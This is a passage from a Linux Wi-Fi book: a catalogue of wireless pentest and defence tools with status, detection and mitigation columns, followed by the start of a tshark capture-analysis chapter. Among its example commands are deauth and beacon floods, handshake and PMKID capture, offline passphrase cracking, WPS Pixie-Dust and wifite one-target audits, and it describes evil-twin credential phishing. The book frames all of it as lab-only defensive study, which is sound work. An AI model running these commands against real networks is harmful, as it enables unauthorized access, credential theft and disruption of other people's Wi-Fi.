**Dual-use, authorized use only.** Every tool below is dual-use: the same
monitor-capable adapters and programs test and defend your own networks and run
the WIDS sensors of §18.8. Use them **only** on networks you own or are
authorized to assess (§18 legal box; France Code pénal 323-1 et seq.). Every
demonstration in this book runs against the lab's `mac80211_hwsim` virtual radios
(§19.10), never real RF. No new weaponized code is distributed here — each entry
*describes* the tool.
:::

**Version note.** Versions marked "(Debian trixie)" were confirmed with
`--version`/`--help` in a throwaway `debian:trixie` container while writing this
edition (Dec 2026). Tools not packaged in Debian trixie main are marked
**"Kali/source"** (they ship in Kali Linux's `kali-tools-wireless` metapackage or
build from their upstream repo); their versions are left unpinned and should be
checked on the target distro. `wpa_supplicant`/`hostapd` are **2.10** in Debian
trixie; upstream current is **2.11**.

**Reading the status column.** *maintained* = active upstream; *stable* = mature,
low churn; *legacy* = works but superseded; *unmaintained* = no recent releases,
use with care.

## 19.1 Recon and scanning

The first phase: enumerate radios, BSSes, clients and security posture. Passive
scanning only listens (beacons/probe-responses); active scanning transmits probe
requests. Hidden SSIDs are discovered either by catching a legitimate client's
association (the SSID is in its probe/assoc request) or, intrusively, by
deauthing to force a reconnect (§18.2). OUI fingerprinting maps the first 3
MAC octets to a vendor (`/usr/share/ieee-data/oui.txt`) to profile devices.

| Tool | Type | Needs | Package / version | Status | What it does | Detect / mitigate |
|---|---|---|---|---|---|---|
| `iw dev … scan` | CLI, nl80211 | managed iface, root | iw 6.9 (Debian trixie) | maintained | active/passive scan; BSS/IE/RSN dump | active scan emits probe reqs; baseline for WIDS |
| `iw dev` / `iw list` | CLI, nl80211 | any | iw 6.9 | maintained | list PHYs, interfaces, capabilities | read-only |
| `nmcli dev wifi` | CLI (NetworkManager) | NM running | NM 1.50+ | maintained | user-space scan list, security column | benign |
| `wpa_cli scan` / `scan_results` | CLI | wpa_supplicant running | 2.10 | maintained | trigger scan, read BSS table | benign |
| `iwctl station … scan` | CLI (iwd) | iwd running | iwd 3.x | maintained | iwd's scan/network list | benign |
| `airodump-ng` | CLI, monitor | monitor iface, root | aircrack-ng 1.7 (Debian trixie) | stable | live AP/client/channel survey; writes pcap/CSV | passive; precursor to capture (§19.2) |
| `kismet` | daemon + web UI | monitor iface(s) | Kali/source | maintained | passive wardriving, channel hop, logging, **WIDS** | the sensor itself (§19.9) |
| `bettercap` `wifi.recon` | framework (Go) | monitor iface | Kali/source | maintained | scriptable recon (`wifi.recon`, `wifi.show`) | also attacks — treat as hostile if unexpected |
| `wifite` | Python wrapper | monitor iface, root | Kali/source | maintained | automates recon→capture→crack over aircrack/hcx | very loud; deauths by default |
| `wifi-recon.sh` (repo) | shell + iw | managed iface | `examples/shell/` | maintained | read-only inventory: BSSID/ch/sig/SSID/security | **defensive**; compare runs for evil twins |
| `horst` | ncurses | monitor iface | Kali/source | legacy | lightweight live frame/node/channel stats | passive |
| `wavemon` | ncurses | managed iface | 0.9.1 (Debian trixie) | stable | live link/signal/noise of your own station | read-only |
| `lswifi` | CLI (Python) | managed iface | pip (source) | maintained | detailed scan incl. 802.11 capabilities/IEs | read-only |

Typical lines:

```sh
sudo iw dev wlan0 scan | less              # full IE/RSN dump, one BSS/section
nmcli -f SSID,BSSID,CHAN,SECURITY dev wifi  # user-space view
sudo airodump-ng -w survey --output-format pcap,csv mon0
examples/shell/wifi-recon.sh -i wlan0      # read-only inventory (repo)
```

**`bettercap` Wi-Fi module in depth.** `bettercap` (Go) is an interactive
framework; its `wifi` module spans recon *and* attack, so a defender should
treat unexpected bettercap traffic as hostile. Key commands: `wifi.recon on`
(enumerate APs/clients), `wifi.recon.channel 1,6,11` (constrain hopping),
`wifi.show` (table), `wifi.assoc <bssid>` (solicit PMKID), and
`wifi.deauth <bssid>` (deauth — authorized testing only; §18.2). It writes
handshakes/PMKID for offline cracking and scriptable via caplets. Needs a
monitor-capable adapter and root. Detection: its deauth/assoc bursts are the
usual WIDS signatures; mitigation is PMF. Against the lab, point it only at your
own hwsim radios.

## 19.2 Capture and decode

Recording frames to disk for analysis, handshake/PMKID capture, and decode.
Host-side tools (`tcpdump`/`tshark`/Wireshark on a monitor iface) see whatever the
driver surfaces with radiotap; see Chapter 17 for monitor-mode setup and the
radiotap header, and Annex B.8 for Wireshark display filters.

| Tool | Type | Needs | Package / version | Status | What it does | Detect / mitigate |
|---|---|---|---|---|---|---|
| `tcpdump` | CLI, libpcap | monitor iface | 4.99.5 (Debian trixie) | maintained | live capture, type/subtype filters, radiotap | passive |
| `tshark` / Wireshark | CLI / GUI | monitor iface | current | maintained | deep decode: `wlan.*`/`eapol`, handshake, expert | passive; `-z expert` aids WIDS |
| `airodump-ng` | CLI, monitor | monitor iface, root | aircrack-ng 1.7 | stable | capture beacons + **EAPOL handshake** to pcap | the deauth that precedes it is the signal |
| `hcxdumptool` | CLI, monitor | monitor iface, root | 6.3.5 (2024) (Debian trixie) | maintained | capture **PMKID + handshakes** (clientless) to pcapng | association/EAPOL from unknown client to your AP |
| `hcxpcapngtool` | CLI (hcxtools) | pcapng input | 6.3.5 (Debian trixie) | maintained | convert capture → hashcat `22000`/`16800` hash | offline step; no RF |

```sh
# capture only the 4-way handshake for one BSSID/channel
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w hs mon0
# clientless PMKID + handshake capture, then convert for hashcat
sudo hcxdumptool -i mon0 -w dump.pcapng
hcxpcapngtool -o hash.22000 dump.pcapng
```

**`hcxdumptool` / `hcxtools` in depth.** `hcxdumptool` is the modern,
single-purpose PMKID + handshake capturer (ZeroBeat, 6.3.5): it associates
briefly to solicit the PMKID from EAPOL msg 1 (no client needed, §18.10.5) and
also records full 4-way handshakes, writing pcapng. Newer releases are
deliberately conservative about transmitting (to avoid collateral deauth) and
expect an explicit BPF/filter for the target. The companion `hcxpcapngtool`
converts pcapng → hashcat `22000` (and `16800`); `hcxhashtool` filters the hash
list by BSSID/ESSID. Needs a monitor-capable adapter and root. Detection: the
association/EAPOL to your AP from an unknown client (§18.8). Against the lab it
captures the PMKID/handshake from your own hwsim AP.

## 19.3 Injection and spoofing

Transmitting crafted 802.11 frames from a monitor VIF (mechanics in §17.3:
radiotap header + 802.11 frame written to the monitor socket; FullMAC cards
usually cannot). These craft or replay frames for testing your own stack/WIDS.

| Tool | Type | Needs | Package / version | Status | What it does | Detect / mitigate |
|---|---|---|---|---|---|---|
| `aireplay-ng` | CLI, injection | monitor iface, root | aircrack-ng 1.7 | stable | deauth, fake auth, ARP replay, **chopchop**/fragmentation (WEP), packet replay, injection test (`-9`) | loud; deauth→PMF; WEP replay→retire WEP |
| Scapy `dot11` | Python library | monitor iface (TX), root | scapy 2.6.1 (Debian trixie) | maintained | craft/parse **any** 802.11 frame; `sendp()` injects via monitor iface | describe only (not weaponized here); build/parse for tests |
| `mdk4` | CLI, injection | monitor iface, root | 4.2 (Debian trixie) | maintained | beacon/deauth/auth/probe floods, CSA, SA-query | WIDS stress test; see §18.2 |
| `macchanger` | CLI | iface down, root | 1.7.0 (Debian trixie) | stable | set/randomize the interface MAC (spoofing, privacy) | benign on your host; MAC randomization is a defense (§12) |
| `bettercap` `wifi.deauth` | framework | monitor iface | Kali/source | maintained | scripted deauth/assoc injection | treat as hostile; PMF |

```sh
sudo aireplay-ng --test mon0                 # injection capability test (-9)
sudo aireplay-ng --deauth 5 -a AA:BB:CC:DD:EE:FF mon0   # lab AP only
sudo macchanger -r wlan0                      # random MAC (iface down first)
```

Channel-switch-announcement injection and beacon/probe spoofing are built with
Scapy or `mdk4` and are described in §18.2/§18.4; this book crafts them only
against hwsim.

## 19.4 Handshake / PMKID cracking

Offline work — no radio. Takes a captured handshake/PMKID and tests passphrases.
Success depends on passphrase weakness; SAE (WPA3) is not offline-crackable
(§18.3). Run only against material from your own network.

| Tool | Type | Needs | Package / version | Status | What it does | Detect / mitigate |
|---|---|---|---|---|---|---|
| `aircrack-ng` | CLI, CPU | pcap + wordlist | 1.7 (Debian trixie) | stable | WEP statistical; WPA/WPA2 dictionary crack | n/a (offline); long random PSK defeats it |
| `hashcat` | CLI, GPU | hash + wordlist/mask | 6.2.6 (Debian trixie) | maintained | modes **22000** (PMKID+EAPOL), **22001** (PMK), 16800/16801 (PMKID), 2500/2501 (legacy), 5500 (MSCHAPv2) | offline; strong PSK / EAP-TLS |
| `john` (JtR) | CLI, CPU/GPU | hash + rules | current | maintained | alternative cracker, rich rule engine | offline |
| `cowpatty` | CLI, CPU | pcap + wordlist/PMK table | 4.8 (Debian trixie) | legacy | WPA-PSK dictionary; precomputed PMK tables | offline |
| `pyrit` | CLI, GPU | pcap + DB | source | unmaintained | historic GPU PMK precomputation | offline; largely superseded by hashcat |

```sh
aircrack-ng -w rockyou.txt -b AA:BB:CC:DD:EE:FF hs-01.cap
hashcat -m 22000 hash.22000 rockyou.txt      # PMKID+EAPOL unified mode
```

**`hashcat` modes for Wi-Fi.** The relevant hash-modes (verified, hashcat
6.2.6): **22000** `WPA-PBKDF2-PMKID+EAPOL` — the unified modern mode (handshake
*and* PMKID); **22001** `WPA-PMK-PMKID+EAPOL` — crack from a precomputed PMK;
**16800** / **16801** — legacy PMKID-only (PBKDF2 / PMK); **2500** / **2501** —
legacy EAPOL (deprecated, superseded by 22000); **5500** `NetNTLMv1` is used for
the MSCHAPv2 challenge/response harvested by `hostapd-wpe`/`eaphammer` (§19.6).
Attack types combine with these: `-a 0` wordlist, `-a 3` mask/brute,
`-a 6/7` hybrid, with `-r` rule files. GPU-bound and entirely offline; no bearing
on SAE, which is not offline-crackable.

## 19.5 Deauth, DoS and stress tools

Used to *test* a WIDS and an AP's resilience — loud by design. See §18.2 for the
attack mechanics and PMF mitigation.

| Tool | Type | Needs | Package / version | Status | What it does | Detect / mitigate |
|---|---|---|---|---|---|---|
| `aireplay-ng --deauth` | CLI, injection | monitor iface | aircrack-ng 1.7 | stable | targeted/broadcast deauth | deauth-flood signature; **PMF** |
| `mdk4` | CLI, injection | monitor iface | 4.2 (Debian trixie) | maintained | `d` deauth, `b` beacon flood, `a` auth flood, `p` probe, `w` CSA/WIDS-confuse | flood signatures (§18.8); PMF, rate limits |

```sh
# modes against the lab's own hwsim AP only:
sudo mdk4 mon0 d -c 6                 # deauth on channel 6
sudo mdk4 mon0 b -c 6                 # beacon/SSID flood (WIDS test)
```

## 19.6 Rogue-AP, evil-twin and enterprise frameworks

Stand up an AP you control to test client behavior, captive portals and
enterprise credential handling (§18.4, §18.6).

| Tool | Type | Needs | Package / version | Status | What it does | Detect / mitigate |
|---|---|---|---|---|---|---|
| `hostapd` + portal | daemon | AP-capable iface | 2.10 (Debian trixie) | maintained | legitimate/soft AP; base for a controlled evil twin | WIDS: new BSSID for known SSID |
| `hostapd-mana` | daemon (patched hostapd) | AP iface | Kali/source | maintained | **KARMA/MANA** rogue AP, catches directed probes | probe-response storm; one radio many SSIDs |
| `airbase-ng` | CLI (aircrack) | monitor iface | aircrack-ng 1.7 | stable | soft AP / KARMA / caffe-latte | rogue-AP signatures |
| `eaphammer` | framework (Python) | AP iface | Kali/source | maintained | 802.1X evil twin, **PEAP/GTC downgrade**, EAP relay, cred capture | validate server cert; EAP-TLS; PMF |
| `hostapd-wpe` | daemon (patched) | AP iface | Kali/source | maintained | rogue RADIUS: capture EAP MSCHAPv2 for offline crack | cert validation; also a defensive audit tool |
| `wifiphisher` | framework (Python) | 2× iface | Kali/source | maintained | evil twin + captive-portal phishing automation | user training; WIDS; 802.1X |
| `Fluxion` | shell framework | 2× iface | source | maintained | evil twin + deauth + PSK-validating portal | WIDS; PMF stops the deauth herding |
| `berate_ap` | shell (create_ap fork) | AP iface | source | maintained | quickly script a soft AP / rogue AP for tests | WIDS |
| `crEAP` | script | monitor iface | source | legacy | harvest EAP identities/MSCHAPv2 from the air | audit which clients leak identities |

**`eaphammer` / `hostapd-wpe` in depth.** Both stand up a rogue 802.1X
authenticator to audit enterprise clients (§18.6, §18.10.9). `hostapd-wpe` is a
patched hostapd that logs the EAP identity and the MSCHAPv2 challenge/response
(crack with `hashcat -m 5500` or `asleap`). `eaphammer` wraps this with a
one-command evil-twin + rogue-RADIUS, supports **PEAP/GTC downgrade** and
credential capture, and can generate the certificate. Both need an AP-capable
interface and root. Detection/mitigation: the rogue enterprise SSID is a WIDS
signature; the fix is strict server-certificate validation and EAP-TLS.

**`wifiphisher` in depth.** A Python framework that automates evil-twin +
captive-portal phishing: it deauths the real AP, presents a cloned SSID, and
serves a scenario page (fake firmware upgrade, router login, OAuth) to harvest
the PSK or web credentials. Needs two interfaces (one AP, one for deauth) and
root. It is social-engineering, not a crypto attack; defense is user awareness,
802.1X, and a WIDS that flags the deauth + rogue SSID.

Mitigations throughout: **OWE** for open networks, **PMF** to stop deauth/CSA
herding, **server-certificate validation** for enterprise, and a WIDS (§18.8)
alerting on a known SSID on a new BSSID/channel.

## 19.7 WPS tools

Target the WPS PIN (§18.5). Disable WPS to retire the whole group.

| Tool | Type | Needs | Package / version | Status | What it does | Detect / mitigate |
|---|---|---|---|---|---|---|
| `wash` | CLI (reaver) | monitor iface | reaver 1.6.6 (Debian trixie) | stable | enumerate WPS-enabled APs and lock state | read-only recon |
| `reaver` | CLI, injection | monitor iface | 1.6.6 (Debian trixie) | stable | WPS **online** PIN brute force; `--pixie-dust` drives pixiewps | EAP-WSC exchange flood; disable WPS, lockout |
| `bully` | CLI, injection | monitor iface | Kali/source | stable | alternative WPS brute force / Pixie-Dust | same signature |
| `pixiewps` | CLI, offline | a captured WPS exchange | 1.4 (Debian trixie) | stable | **offline** Pixie-Dust PIN recovery (weak nonces) | fixed-RNG firmware; disable WPS |

```sh
sudo wash -i mon0                 # which APs expose WPS (lab only)
sudo reaver -i mon0 -b AA:BB:CC:DD:EE:FF -K   # -K = Pixie-Dust (lab AP)
```

**`reaver` / `bully` / `wash` / `pixiewps` in depth.** `wash` (ships with
reaver) passively lists WPS-enabled APs and their lock state — pure recon.
`reaver` (1.6.6) runs the **online** PIN brute force (CVE-2011-5053, §18.10.3)
and, with `-K`/`--pixie-dust`, hands the exchange to `pixiewps` (1.4) for the
**offline** Pixie-Dust recovery; a recovered PIN yields the WPA PSK directly.
`bully` is an independent reimplementation with the same two modes, often more
robust against flaky APs. All need a monitor+injection adapter and root; they
are loud (repeated EAP-WSC exchanges — a WIDS signature). Mitigation: disable
WPS. Run only against your own lab AP with WPS deliberately enabled.

## 19.8 Fuzzing and protocol-test tools

Find implementation bugs and verify a device against known flaws (§18.7). These
are the defender's/researcher's side of the implementation-attack family.

| Tool | Type | Needs | Package / source | Status | What it does | Detect / mitigate |
|---|---|---|---|---|---|---|
| **syzkaller** | coverage kernel fuzzer | build host + hwsim/VM | source (Google) | maintained | fuzz `mac80211`/`cfg80211` via `mac80211_hwsim`; source of upstream fixes | run in CI; report+patch |
| **owfuzz** | 802.11 frame fuzzer | monitor iface / hwsim | source | maintained | fuzz mgmt/EAPOL frames against APs/clients | run against your own gear |
| **wifuzzit** | 802.11 fuzzer | legacy | source | unmaintained | historic Wi-Fi fuzzer (predecessor) | historic reference |
| **FragAttacks** test suite | Python test tool | 2× iface / hwsim | source (Vanhoef) | maintained | test a device for CVE-2020-24586/24587/24588 + 26139…26147 | patch kernel/driver/firmware |
| **Dragonblood** tools | scripts | hostapd/wpa_supplicant | source (Vanhoef) | maintained | test SAE/EAP-pwd for the 2019 side channels | patch; SAE-H2E |
| **greyhound** | 802.11 fuzzing framework | monitor iface | source | research | protocol fuzzing research tool | run on your own gear |

**The Dragonblood tools in depth.** Vanhoef's test suite for WPA3/EAP-pwd
(§18.10.6) is four programs: **dragondrain** (SAE commit flood — tests the
resource-exhaustion DoS, VU#871675), **dragontime** (measures the SAE/EAP-pwd
timing side channel, CVE-2019-9494/13377), **dragonslayer** (attacks EAP-pwd:
reflection / invalid-curve, CVE-2019-9497/9498/9499), and **dragonforce**
(recovers the password offline from information leaked by the side channels).
They run against hostapd/wpa_supplicant you control; a patched (≥ 2.9, SAE-H2E)
stack should show no leak — which is exactly the conformance check a defender
wants. Needs source build; run against your own AP/supplicant only.

The kernel's own `mac80211_hwsim` is what makes safe fuzzing possible: syzkaller
drives a real `cfg80211`/`mac80211` path with no hardware or RF (§22). Treat the
FragAttacks/Dragonblood suites as **conformance checks** for your own equipment.

## 19.9 Blue-team and detection tooling

The defensive counterparts. Concepts and signatures are in §18.8; these are the
programs.

| Tool | Type | Needs | Package / source | Status | What it does | Notes |
|---|---|---|---|---|---|---|
| `kismet` | daemon + web UI | monitor iface(s) | Kali/source | maintained | standing **WIDS/WIPS**: channel hop, log, alert (deauth, rogue, flood) | the pragmatic sensor |
| `nzyme` | server + sensors (Java) | monitor sensor(s) | source | maintained | purpose-built WIDS/WIPS; dashboards, rogue/deauth detection | enterprise model |
| `wifi-ids.sh` (repo) | shell + tcpdump | monitor iface | `examples/shell/` | maintained | deauth/beacon/auth-flood signatures → logger/journald | **defensive** (§18.8) |
| `wifi-monitor.py` (repo) | Python + iw | managed iface | `examples/python/` | maintained | evil-twin / downgrade / channel-move vs baseline | **defensive**; no monitor HW |
| `wifi-audit.sh` (repo) | shell | local host | `examples/shell/` | maintained | PMF/WPS/regulatory/WPA3/MAC-random config audit | **defensive** (§12) |
| `beacon-sniff.py` (repo) | Python + Scapy | monitor iface | `examples/python/` | maintained | log beacons + deauth/disassoc reason codes | **defensive** |
| `tshark -q -z expert` | CLI | pcap / live | current | maintained | protocol-anomaly expert info from capture | analysis aid |
| `auditd` / journald | host logging | — | base system | maintained | persist hostapd/wpa_supplicant/nl80211 events to a SIEM | correlate alerts |

**`kismet` in depth.** Kismet is the reference open-source WIDS/wardriver: it
runs as a daemon with one or more monitor-mode sources, channel-hops, logs to a
kismetdb/pcapng, and exposes a web UI and REST API. It fingerprints APs/clients,
tracks probe requests, and raises built-in alerts — `DEAUTHFLOOD`,
`BCASTDISCON`, `APSPOOF` (rogue/evil-twin), `CHANCHANGE`, `DISASSOCTRAFFIC`,
`NETSTUMBLER`, WPS brute force — which map directly onto the signatures of
§18.8. It needs only a monitor-capable adapter (no injection) and is the
pragmatic choice for a standing sensor; feed its alerts to a SIEM. Purely
passive, so it is itself invisible on the air.

Detection relies on **management-frame visibility** plus **MFP/PMF enforcement**
(so forged mgmt frames are both rare and anomalous), scan-baseline comparison for
rogues, and watching for **OWE/WPA3-transition** downgrade pitfalls (§18.4).

## 19.10 Hardware: chipsets for monitor + injection

**Hardware matters more than software.** The limiting factor is the adapter: it
must support **monitor mode and injection** on the bands you need. FullMAC laptop
cards (many Broadcom/Intel) monitor poorly and usually cannot inject; SoftMAC
cards on `mac80211` are the ones to buy.

| Chipset / driver | Example adapter | Bands | Monitor | Inject | Notes |
|---|---|---|---|---|---|
| **Atheros AR9271 / `ath9k_htc`** | Alfa AWUS036NHA, TP-Link TL-WN722N v1 | 2.4 | yes | yes | the long-time *reference*; flawless injection; 2.4 GHz only |
| **Atheros / `ath9k`** | mini-PCIe cards | 2.4/5 | yes | yes | best in-tree SoftMAC behavior |
| **MediaTek MT7612U / `mt76`** | Alfa AWUS036ACM | 2.4/5 | yes | yes | solid dual-band monitor+inject |
| **MediaTek MT7921 / `mt76`** | newer USB/M.2 | 2.4/5/6 | yes | yes | Wi-Fi 6/6E, good mainline support |
| **Ralink RT3070 / `rt2800usb`** | Alfa AWUS036NH | 2.4 | yes | yes | classic, widely compatible |
| **Realtek RT8812AU / `rtl8812au`** | Alfa AWUS036ACH | 2.4/5 | yes | partial | needs out-of-tree driver; injection quality varies |
| **nexmon (Broadcom `brcmfmac`)** | Raspberry Pi, some Broadcom | 2.4/(5) | patched | patched | firmware patch adds monitor/inject on otherwise-limited chips |
| **`mac80211_hwsim`** | *virtual* | any | yes | yes | **the safe lab**: software radios, no RF, no hardware |

::: note
**Why `mac80211_hwsim` is the lab.** `modprobe mac80211_hwsim radios=N` creates
fully virtual 802.11 radios that talk through a software medium, driving the real
`cfg80211`/`mac80211` path with `hostapd` and `wpa_supplicant`/`iwd` and no RF.
Every offensive demonstration in this book runs here — you can deauth, stand up
an evil twin, capture a handshake and crack a passphrase **you set yourself**,
all without a licence, an antenna, or touching a real network (§22). It is the
only lawful way to exercise these tools end to end with no authorized target.
:::

## 19.11 Distributions and toolkits

| Bundle | Contents | Notes |
|---|---|---|
| **Kali Linux `kali-tools-wireless`** | aircrack-ng, kismet, reaver, bully, wifite, mdk4, hcxtools/hcxdumptool, bettercap, eaphammer, wifiphisher, hostapd-wpe, pixiewps, cowpatty, fern, … | the standard pentest metapackage; most tools preinstalled/patched |
| **aircrack-ng suite** | `airmon-ng`, `airodump-ng`, `aireplay-ng`, `aircrack-ng`, `airbase-ng`, `packetforge-ng`, `airdecap-ng`, `airolib-ng` | the core capture/inject/crack suite; in Debian main (1.7) |
| **hcxtools + hcxdumptool** | `hcxdumptool`, `hcxpcapngtool`, `hcxhashtool`, … | modern PMKID/handshake capture+convert; in Debian main (6.3.5) |
| **Wifislax / Parrot OS** | wireless-focused live distros | alternative bundles |
| **Debian/Ubuntu main** | iw, wpa_supplicant, hostapd, aircrack-ng, hcxtools, mdk4, reaver, pixiewps, cowpatty, macchanger, wavemon, hashcat, scapy | the defender's baseline; **not** bettercap/kismet/horst/wifite/bully/eaphammer (Kali/source) |

So the practical split: the **capture/crack core** (aircrack-ng, hcxtools,
hashcat, mdk4, reaver, scapy) is in Debian main and fine for a defender's audit
box; the **rogue-AP/automation/WIDS frameworks** (kismet, bettercap, eaphammer,
wifiphisher, Fluxion, hostapd-mana, nzyme) come from Kali or source.

## 19.12 Software libraries and the virtual lab

For building your own tools rather than running packaged ones:

- **Scapy `scapy.layers.dot11`** (Python) — craft/parse any 802.11 frame; inject
  via a monitor iface (§19.3). The repo's `beacon-sniff.py` uses it.
- **`libnl` / `nl80211`** from C — the kernel⇄user-space API (Chapter 21); the
  `examples/c` tool lists PHYs/interfaces over it.
- **`mdlayher/wifi`** (Go), the **`nl80211`** crate (Rust), **`pyric`/`pywifi`**
  (Python) — higher-level nl80211 bindings (Chapter 21).
- **Wireshark Lua dissectors** — custom decode for research captures.
- **`mac80211_hwsim`** — virtual radios to test all of the above against a real
  stack with no hardware or RF (§19.10, §22). `virt_wifi` presents an existing
  network as a fake Wi-Fi device for container/VM testing.

## 19.13 The aircrack-ng suite, tool by tool

The suite (Debian trixie: 1.7) is the backbone of Wi-Fi auditing — a set of
single-purpose programs around one capture/inject/crack workflow. All the
over-the-air ones need a monitor+injection adapter and root; run only against
your own lab AP.

**`airmon-ng`** — puts an adapter into monitor mode (creates `wlanXmon`), lists
PHYs, and `airmon-ng check kill` stops NetworkManager/wpa_supplicant that would
fight for the radio. The modern `iw dev … interface add mon0 type monitor`
(§17.1) does the same without the suite.

**`airodump-ng`** — the capture/survey front end (§19.2): lists APs and clients
per channel with security, and with `-c`/`--bssid`/`-w` records the EAPOL 4-way
handshake (and PMKID) of one target to pcap/CSV. The "WPA handshake" banner
confirms a crackable capture.

**`aireplay-ng`** — the injector (§19.3), selected by attack mode:

| Mode | Attack | Use |
|---|---|---|
| `-0` / `--deauth` | Deauthentication | drop a client → force handshake (§18.2) |
| `-1` / `--fakeauth` | Fake authentication | associate to a (WEP) AP without a client |
| `-2` / `--interactive` | Interactive replay | select and replay a chosen frame |
| `-3` / `--arpreplay` | ARP-request replay | generate WEP IVs fast |
| `-4` / `--chopchop` | KoreK chopchop | decrypt a WEP packet without the key |
| `-5` / `--fragment` | Fragmentation | recover WEP keystream for forging |
| `-6` / `--caffe-latte` | Café-latte | attack a WEP *client* (no AP) |
| `-7` / `--cfrag` | Hirte / fragment | client-side WEP keystream recovery |
| `-9` / `--test` | Injection test | confirm the adapter injects |

(Modes 3–7 target WEP and are historical.) `aireplay-ng --test mon0` is the
standard "does this card inject?" check.

**`aircrack-ng`** — the cracker (§19.4): WEP statistical recovery (PTW/KoreK) and
WPA/WPA2 dictionary attack over a captured handshake.

**`airbase-ng`** — the rogue-AP/soft-AP tool (§19.6): stands up an AP, KARMA-style
probe answering, and the caffe-latte/Hirte client attacks.

**`airdecap-ng`** — offline: strip/decrypt WEP/WPA from a capture once you have
the key or passphrase (useful for analysis of your own traffic).

**`packetforge-ng`** — craft custom (e.g. ARP) packets for the WEP injection
attacks above.

**`airolib-ng`** — manage ESSID/PMK databases to speed repeated WPA dictionary
runs (precompute PMKs per SSID).

## 19.14 Automated auditing: wifite

`wifite` (Kali/source) is a Python wrapper that chains the whole workflow into
one command, which is why it is the common "one-button" auditor — and why its
footprint is loud. Given a monitor interface it will: **scan** (airodump) and
rank targets by signal/clients; for each, try **WPS** (reaver/bully + pixiewps,
§19.7), capture a **PMKID** (hcxdumptool, §18.10.5), and capture the **4-way
handshake** (airodump), using **deauth** (aireplay) to force reconnects; then
hand the captures to **aircrack-ng**/**hashcat** for offline cracking against a
wordlist. It validates captures and writes results to a cracked database.

```sh
sudo wifite -i mon0 --kill            # audit all nearby (authorized only)
sudo wifite -i mon0 -b AA:BB:CC:DD:EE:FF --wpa   # one target, handshake only
```

Needs a monitor+injection adapter, root, and the underlying tools installed. It
deauths by default, so every WIDS signature of §18.8 fires; mitigation is the
full §12 stack (PMF, WPS off, strong PSK/SAE). In this book wifite is pointed
**only** at the lab's own hwsim AP with a passphrase set for the exercise.

::: note
Everything in §17–19 is dual-use: the same monitor-capable adapters and tools
test and defend your own networks and run the WIDS sensors of §18.8. Use them
only on networks you own or are authorized to assess.
:::


# 20. Debugging and Testing

Chapter 17 put a radio in monitor mode and recorded frames to disk. This chapter
is what you do next: **analyze** a capture (§20.1), **replay** one honestly
against the lab (§20.2), and **debug and test** the Linux stack itself (§20.3) —
mac80211 tracing, debugfs, dynamic debug, the supplicant/AP logs, the kernel
selftests and the hwsim test framework. The frame fields the filters below name
are Chapter 8; the attack **signatures** you alert on are §18.8; the capture
mechanics are Chapter 17. Everything runs against `mac80211_hwsim`, never real
RF.

## 20.1 Analyzing a capture

`tshark` is the analytical engine (the GUI is Wireshark, the same dissectors).
The two levers are **display filters** (`-Y`, the `wlan.*`/`eapol` field language)
and **field extraction** (`-T fields -e …`, for piping into `sort`/`awk`/a
script).

### The display filters that matter

| You want | Filter |
|---|---|
| a frame type/subtype | `wlan.fc.type==0` (mgmt) / `==1` (ctrl) / `==2` (data); `wlan.fc.type_subtype==0x08` (beacon) |
| by address | `wlan.sa==`, `wlan.da==`, `wlan.ta==`, `wlan.ra==`, `wlan.bssid==` |
| an SSID | `wlan.ssid=="lab-cap"` |
| the handshake | `eapol`; one message: `wlan_rsna_eapol.keydes.msgnr==3` |
| a deauth/disassoc reason | `wlan.fc.type_subtype==0x0c`, `wlan.fixed.reason_code` |
| protected / PMF | `wlan.fc.protected==1`, `wlan.mmie` |
| corrupt frames | `radiotap.flags.badfcs==1` |

### Field extraction

A one-line census of who transmitted what, with per-frame signal:

```sh
tshark -r cap.pcap -Y 'wlan.fc.type_subtype' \
  -T fields -e frame.number -e wlan.fc.type_subtype -e wlan.sa -e wlan.da \
  -e radiotap.dbm_antsignal | head
# count frames per subtype
tshark -r cap.pcap -T fields -e wlan.fc.type_subtype | sort | uniq -c | sort -rn
```

Against the lab capture this yields the real distribution (`capture-decode.txt`):
225 beacons (`0x0008`), QoS data (`0x0028`/`0x002c`), action (`0x000d`), auth
(`0x000b`), probe req/resp (`0x0004`/`0x0005`), assoc (`0x0000`/`0x0001`).

### Following a 4-way handshake

```sh
tshark -r cap.pcap -Y eapol \
  -T fields -e frame.number -e wlan.sa -e wlan.da \
  -e wlan_rsna_eapol.keydes.msgnr -e eapol.type
```

The lab capture carries **two complete handshakes** — the initial association and
the one forced by the AP-side deauth (§18.2) — each a clean M1→M2→M3→M4:

```text
60	02:00:00:00:00:00	02:00:00:00:01:00	1	3   <- AP sends ANonce
61	02:00:00:00:01:00	02:00:00:00:00:00	2	3   <- STA sends SNonce+MIC
62	02:00:00:00:00:00	02:00:00:00:01:00	3	3   <- AP installs PTK/GTK
63	02:00:00:00:01:00	02:00:00:00:00:00	4	3   <- STA ACKs
313 … 316  (second handshake, after the deauth)
```

This is the capture an attacker needs to offline-crack a WPA2 PSK (§18.3) — and
the capture Wireshark needs to decrypt the data payloads (§17.5). See the
sequence diagram `seq-4way` (§8.6.4) for what each message carries.

### Spotting a deauth flood

A single deauth is routine; a *burst* spoofing the AP's address is the classic
precursor to a handshake capture (§18.2, §18.8). Extract reason codes and rate:

```sh
tshark -r cap.pcap -Y 'wlan.fc.type_subtype==0x0c' \
  -T fields -e frame.number -e wlan.sa -e wlan.da -e wlan.fixed.reason_code
```

The lab's one AP-initiated deauth shows as reason `0x0002` ("previous
authentication no longer valid"). A flood would be many per second from the same
(often spoofed) BSSID; `wifi-ids.sh` (Chapter 21) thresholds exactly this.

### Expert info, I/O statistics, aggregation

```sh
tshark -r cap.pcap -q -z expert          # malformed, retransmits, assumptions
tshark -r cap.pcap -q -z io,stat,1       # frames/bytes per second
```

On hwsim the expert pane warns that PHY detail (PLCP type, STBC, FEC) "was not
available" — because the PHY is emulated (§17.2). **A-MSDU/A-MPDU** reassembly is
driven by `wlan_aggregate`/`radiotap.ampdu.reference`; real A-MPDU delimiters are
a true-PHY-only field, so aggregation capture is **spec-only in the lab** (§8.4.3,
§17.2).

### Capture surgery: editcap, mergecap, reordercap, text2pcap

| Tool | Does |
|---|---|
| `capinfos` | summary: count, duration, DLT, start/end, SHA |
| `editcap` | slice (`-r … 1-90`), convert format (`-F pcapng`), add comments (`-a`), split |
| `mergecap` | merge several captures into one (timestamp-ordered) |
| `reordercap` | fix out-of-order timestamps in place |
| `text2pcap` | rebuild a pcap from a hex dump (`tshark -x` output, or logs) |

```sh
editcap -F pcapng cap.pcap conv.pcapng
mergecap -w all.pcapng a.pcapng b.pcapng
